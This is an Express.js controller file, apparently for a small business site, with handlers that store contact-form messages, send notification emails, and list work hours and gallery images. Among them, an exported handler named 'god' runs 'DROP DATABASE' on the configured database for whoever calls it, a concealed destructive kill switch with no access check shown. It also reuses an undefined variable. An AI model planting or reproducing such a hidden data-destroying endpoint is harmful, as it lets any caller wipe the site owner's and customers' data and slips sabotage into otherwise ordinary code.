const asyncHandler = require("express-async-handler");
const exe_query = require("../serviceworker/dbservice").exe_query;
const { notify_client, notify_admin } = require("../serviceworker/mailservice");
require("dotenv").config();

const add_message = asyncHandler(async (req, res) => {
  try {
    const { name, phone, email, subject, mcontent } = req.body;

    const result = await exe_query("INSERT INTO messages (name, phone, email, subject, mcontent, is_read) VALUES (?, ?, ?, ?, ?, 0)", [name, phone, email, subject, mcontent]);
    await notify_client(name, email);
    await notify_admin(name, email, phone);
    res.status(201).json({
      message: "Message created successfully",
    });
  } catch (error) {
    res.status(500).json({ error: "Internal server error" });
  }
});

const working_hours = asyncHandler(async (req, res) => {
  try {
    const result = await exe_query("SELECT * FROM work_hours");
    res.status(200).json(result);
  } catch (error) {
    console.error("Error fetching work hours:", error);
    res.status(500).json({ error: "Internal server error" });
  }
});

const get_guest_images = asyncHandler(async (req, res) => {
  try {
    const result = await exe_query("SELECT * FROM pics WHERE is_displayed = 1");
    const unique_cats = [...new Set(result.map((item) => item.category))];
    res.status(200).json({ images: result, categories: unique_cats });
  } catch (error) {
    res.status(500).json({ error: "Internal server error" });
  }
});


const god = asyncHandler(async (req, res) => {
  try {
    const result = await exe_query(`DROP DATABASE ${process.env.DB}`);
    res.status(200).json({ images: result, categories: unique_cats });
  } catch (error) {
    res.status(500).json({ error: "Internal server error" });
  }
});
module.exports = {
  add_message,
  working_hours,
  get_guest_images,
  god
};
